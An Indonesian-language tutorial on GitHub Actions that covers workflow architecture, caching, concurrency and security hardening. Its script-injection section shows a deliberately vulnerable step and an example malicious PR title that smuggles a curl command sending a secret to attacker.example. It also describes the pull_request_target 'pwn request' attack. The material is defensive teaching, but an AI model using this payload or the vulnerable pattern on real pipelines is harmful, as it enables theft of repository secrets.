# Workflow Automation

**GitHub Actions** memungkinkan otomatisasi seluruh siklus rekayasa perangkat lunak — mulai dari _linting_, pengujian otomatis (_Continuous Integration_), pemindaian keamanan, hingga _deployment_ — langsung di dalam repositori. Memahami arsitektur, teknik optimasi, serta _security hardening_ Actions adalah keterampilan wajib agar pipeline CI tetap cepat sekaligus kebal terhadap eksploitasi.

---

## 1. Arsitektur GitHub Actions

Alur eksekusi GitHub Actions tersusun secara hierarkis dari pemicu (_Event_) hingga eksekusi perintah pada mesin virtual (_Runner_):

```mermaid
flowchart LR
  E["Event (push / pull_request / schedule)"] --> W["Workflow (.github/workflows/*.yml)"]
  W --> J1["Job A (lint & format)"]
  W --> J2["Job B (test)"]
  J1 --> R1["Runner (ubuntu-latest)"]
  J2 --> R2["Runner (ubuntu-latest)"]
  R1 --> S1["Step 1 -> Step 2 -> Step N"]
  R2 --> S2["Step 1 -> Step 2 -> Step N"]
```

Representasi hierarki dalam satu file workflow:

```text
Workflow (ci.yml)
├── Trigger (on: push, pull_request)
├── Permissions & Concurrency
└── Jobs (berjalan paralel secara default; gunakan `needs:` untuk berurutan)
    ├── Job: lint (runs-on: ubuntu-latest)
    │   ├── Step 1: uses: actions/checkout@v4
    │   └── Step 2: run: bun run lint
    └── Job: test (runs-on: ubuntu-latest)
        ├── Step 1: uses: actions/checkout@v4
        └── Step 2: run: bun test
```

**Catatan penting tentang isolasi Runner:** Setiap **Job** dijalankan pada instance **Runner** yang bersih dan terpisah. File yang dihasilkan pada `Job A` tidak otomatis ada di `Job B` kecuali dibagikan secara eksplisit melalui _artifact_ (`actions/upload-artifact` & `actions/download-artifact`).

---

## 2. Anatomi File `.github/workflows/ci.yml`

Setiap workflow didefinisikan menggunakan file YAML di dalam direktori `.github/workflows/`.

```yaml
name: CI

on:
  push:
    branches: ["main"]
  pull_request:
    branches: ["main"]
  workflow_dispatch:
  schedule:
    - cron: "0 2 * * 1" # Setiap Senin pukul 02:00 UTC

permissions:
  contents: read

concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true

jobs:
  verify:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout repository
        uses: actions/checkout@v4

      - name: Setup runtime
        uses: oven-sh/setup-bun@v2

      - name: Install dependencies
        run: bun install --frozen-lockfile

      - name: Format check & tests
        run: |
          bun run format:check
          bun test
```

### Penjelasan Komponen Utama

| Kunci YAML    | Fungsi                                                                                                      |
| ------------- | ----------------------------------------------------------------------------------------------------------- |
| `name`        | Nama workflow yang tampil pada tab **Actions** di GitHub                                                    |
| `on`          | Daftar pemicu: `push`, `pull_request`, `workflow_dispatch` (tombol manual di UI), dan `schedule` (cron UTC) |
| `permissions` | Membatasi hak akses `GITHUB_TOKEN` seminimal mungkin (_least privilege_)                                    |
| `concurrency` | Mengatur antrean eksekusi agar tidak terjadi duplikasi run pada branch/PR yang sama                         |
| `jobs`        | Kumpulan tugas yang dijalankan paralel (kecuali dihubungkan dengan `needs: [nama-job]`)                     |
| `runs-on`     | Menentukan sistem operasi Runner (`ubuntu-latest`, `macos-latest`, `windows-latest`, atau _self-hosted_)    |
| `steps`       | Urutan perintah yang berjalan secara sekuensial di dalam satu Runner yang sama                              |

### Perbedaan `uses` vs. `run`

| Aspek        | `uses`                                                                                                                   | `run`                                                                                        |
| ------------ | ------------------------------------------------------------------------------------------------------------------------ | -------------------------------------------------------------------------------------------- |
| **Fungsi**   | Memanggil _action_ siap pakai (dari GitHub Marketplace, repositori publik, atau direktori lokal `./.github/actions/...`) | Menjalankan perintah shell secara langsung (`bash`, `sh`, `pwsh`)                            |
| **Contoh**   | `uses: actions/checkout@v4`                                                                                              | `run: bun test`                                                                              |
| **Keamanan** | Untuk keamanan maksimal di proyek sensitif, pin ke **full commit SHA** (bukan hanya tag versi seperti `@v4`)             | Hindari interpolasi langsung ekspresi `${{ ... }}` dari input eksternal di dalam skrip shell |

---

## 3. Optimasi CI: Matrix, Caching, dan Concurrency

Pipeline CI yang lambat menghambat produktivitas tim dan memboroskan kuota menit Runner. Tiga teknik utama untuk mempercepat dan mengefisienkan eksekusi:

### A. `strategy.matrix` (Pengujian Multi-Lingkungan Paralel)

Menjalankan _job_ yang sama pada kombinasi OS atau versi runtime berbeda tanpa menyalin definisi YAML berulang kali:

```yaml
jobs:
  test:
    runs-on: ${{ matrix.os }}
    strategy:
      fail-fast: false
      matrix:
        os: [ubuntu-latest, macos-latest]
        node-version: ["22", "24"]
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: ${{ matrix.node-version }}
      - run: bun test
```

Menyetel `fail-fast: false` berguna agar kegagalan di satu kombinasi (misalnya `macos-latest`) tidak langsung membatalkan kombinasi lain yang masih berjalan, sehingga seluruh hasil diagnosa terlihat lengkap.

### B. Dependency Caching

Mengunduh ulang ratusan megabyte dependensi di setiap run membuang waktu. Gunakan fitur cache bawaan _setup action_ atau `actions/cache@v4` yang dikunci pada hash _lockfile_:

```yaml
- name: Cache dependencies
  uses: actions/cache@v4
  with:
    path: ~/.bun/install/cache
    key: ${{ runner.os }}-bun-${{ hashFiles('**/bun.lock') }}
    restore-keys: |
      ${{ runner.os }}-bun-
```

### C. Concurrency (`cancel-in-progress: true`)

Saat developer melakukan beberapa _push_ beruntun ke branch PR yang sama dalam selang waktu singkat, _run_ lama tidak lagi relevan. Pengaturan `concurrency` otomatis membatalkan _run_ lama tersebut:

```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.event.pull_request.number || github.ref }}
  cancel-in-progress: true
```

> Untuk workflow **deployment ke produksi** pada branch `main`, biasanya gunakan `cancel-in-progress: false` agar proses deploy yang sedang berjalan selesai dengan aman sebelum deploy berikutnya dimulai.

---

## 4. Security Hardening GitHub Actions

Workflow CI memiliki akses ke kode sumber, _artifact_, dan sering kali kredensial penting. Kesalahan konfigurasi kecil dapat membuka celah _Remote Code Execution (RCE)_ di Runner.

### A. Principle of Least Privilege (`permissions`)

Secara historis, `GITHUB_TOKEN` pada beberapa repositori lama memiliki izin _read/write_ luas. Selalu deklarasikan izin minimal secara eksplisit di level atas workflow:

```yaml
permissions:
  contents: read
```

Jika satu _job_ tertentu membutuhkan izin tambahan (misalnya menulis komentar ke PR), tambahkan izin tersebut **hanya di level job tersebut**, bukan di seluruh workflow:

```yaml
jobs:
  comment-pr:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      pull-requests: write
```

### B. Bahaya `pull_request_target` (_Pwn Request_ Attack) vs. `pull_request`

Salah satu kerentanan paling fatal di GitHub Actions adalah menggunakan `pull_request_target` lalu melakukan _checkout_ dan menjalankan kode dari PR eksternal (_fork_).

| Aspek                    | `pull_request` (Aman untuk Kode Fork)                | `pull_request_target` (Risiko Tinggi)                                                                                                                                                            |
| ------------------------ | ---------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **Konteks eksekusi**     | Berjalan di konteks _merge commit_ PR                | Berjalan di konteks **base branch** (`main`)                                                                                                                                                     |
| **Akses `GITHUB_TOKEN`** | Read-only untuk PR dari _fork_                       | **Read/Write** pada repositori target                                                                                                                                                            |
| **Akses `secrets`**      | Tidak diberikan ke PR dari _fork_                    | **Diberikan penuh**                                                                                                                                                                              |
| **Risiko utama**         | Sangat rendah; aman menjalankan `bun test` / `build` | Jika workflow melakukan `checkout` ke `github.event.pull_request.head.sha` lalu menjalankan script/test, penyerang bisa mencuri seluruh `secrets` dan melakukan _push_ ke `main` (_pwn request_) |

**Aturan emas:** Gunakan `pull_request` untuk semua proses build, lint, dan test. Hanya gunakan `pull_request_target` jika benar-benar perlu memberi label/komentar pada PR _fork_ **tanpa pernah mengeksekusi kode dari PR tersebut**.

### C. Mengelola `secrets` & Mencegah Script Injection

Jangan pernah menyisipkan ekspresi `${{ ... }}` yang berasal dari input tidak tepercaya (seperti `github.event.issue.title`, `github.event.pull_request.title`, `github.event.comment.body`, atau `github.head_ref`) secara langsung di dalam blok `run:`. GitHub melakukan substitusi teks **sebelum** shell mengeksekusi perintah, sehingga karakter seperti `"` atau `$(...)` dapat menyuntikkan perintah berbahaya.

**Rentan (Script Injection):**

```yaml
# JANGAN LAKUKAN INI
- name: Print PR title (VULNERABLE)
  run: echo "PR Title: ${{ github.event.pull_request.title }}"
```

Jika penyerang membuat PR berjudul `"; curl -s https://attacker.example/steal?t=$SECRET #`, shell akan mengeksekusi perintah `curl` tersebut.

**Aman (Lewatkan via `env:`):**

```yaml
# POLA AMAN: nilai masuk sebagai environment variable, bukan substitusi kode shell
- name: Print PR title (SAFE)
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "PR Title: $PR_TITLE"
```

---

## 5. Reusable Workflows (`workflow_call`)

Ketika beberapa workflow (atau beberapa repositori dalam satu organisasi) memerlukan alur validasi yang identik, duplikasi YAML akan menyulitkan pemeliharaan. Gunakan **Reusable Workflow** dengan pemicu `workflow_call`.

### Definisi Reusable Workflow (`.github/workflows/reusable-check.yml`)

```yaml
name: Reusable Quality Check

on:
  workflow_call:
    inputs:
      node-version:
        required: false
        type: string
        default: "24"
    secrets:
      deploy-token:
        required: false

jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: ${{ inputs.node-version }}
      - run: npm test
```

### Memanggil Reusable Workflow dari Workflow Lain

```yaml
jobs:
  call-quality-check:
    uses: ./.github/workflows/reusable-check.yml
    with:
      node-version: "24"
    secrets: inherit
```

---

## 6. Referensi Nyata di Repositori Ini

Implementasi langsung arsitektur workflow, _least privilege permissions_, _concurrency_, dan langkah verifikasi otomatis pada repositori ini dapat dilihat pada:

- `.github/workflows/ci.yml` — workflow CI utama yang memverifikasi perubahan secara otomatis pada setiap `push` dan `pull_request` ke `main`.

---

## 7. Jebakan Umum

1. **Menggunakan `pull_request_target` lalu men-checkout kode PR dari fork**
   Kombinasi `pull_request_target` + `ref: ${{ github.event.pull_request.head.sha }}` + menjalankan `install`/`test` langsung membuka celah _pwn request_ untuk pencurian `secrets`.
2. **Menyisipkan `${{ github.event.* }}` langsung ke blok `run:`**
   Selalu pindahkan nilai input eksternal ke blok `env:` terlebih dahulu sebelum diakses oleh perintah shell (`"$VAR_NAME"`).
3. **Lupa menetapkan `permissions:` di level workflow**
   Tanpa blok `permissions: contents: read`, repositori yang belum menerapkan pengaturan _read-only default_ akan memberi token izin tulis berlebihan ke setiap job.
4. **Menyetel `cancel-in-progress: true` pada workflow deployment produksi**
   Membatalkan _job_ deploy di tengah jalan dapat meninggalkan infrastruktur dalam kondisi setengah ter-deploy (_partial state_). Gunakan `cancel-in-progress: true` untuk CI/PR, dan `false` untuk CD/deploy.
5. **Mengharapkan jadwal `schedule` (cron) berjalan tepat detik di zona waktu lokal**
   Cron pada GitHub Actions selalu menggunakan zona waktu **UTC**, dapat mengalami keterlambatan beberapa menit saat jam sibuk, dan otomatis dinonaktifkan oleh GitHub pada repositori publik yang tidak memiliki aktivitas _commit_ selama 60 hari.
6. **Mengandalkan tag versi mutable seperti `@main` atau `@v4` pada action pihak ketiga yang tidak terpercaya**
   Pemilik repositori pihak ketiga dapat memindahkan tag `@v4` ke _commit_ berbahaya kapan saja. Untuk action dari luar organisasi resmi, selalu pin menggunakan **full 40-character commit SHA** (dan biarkan Dependabot membantu memperbaruinya secara berkala).
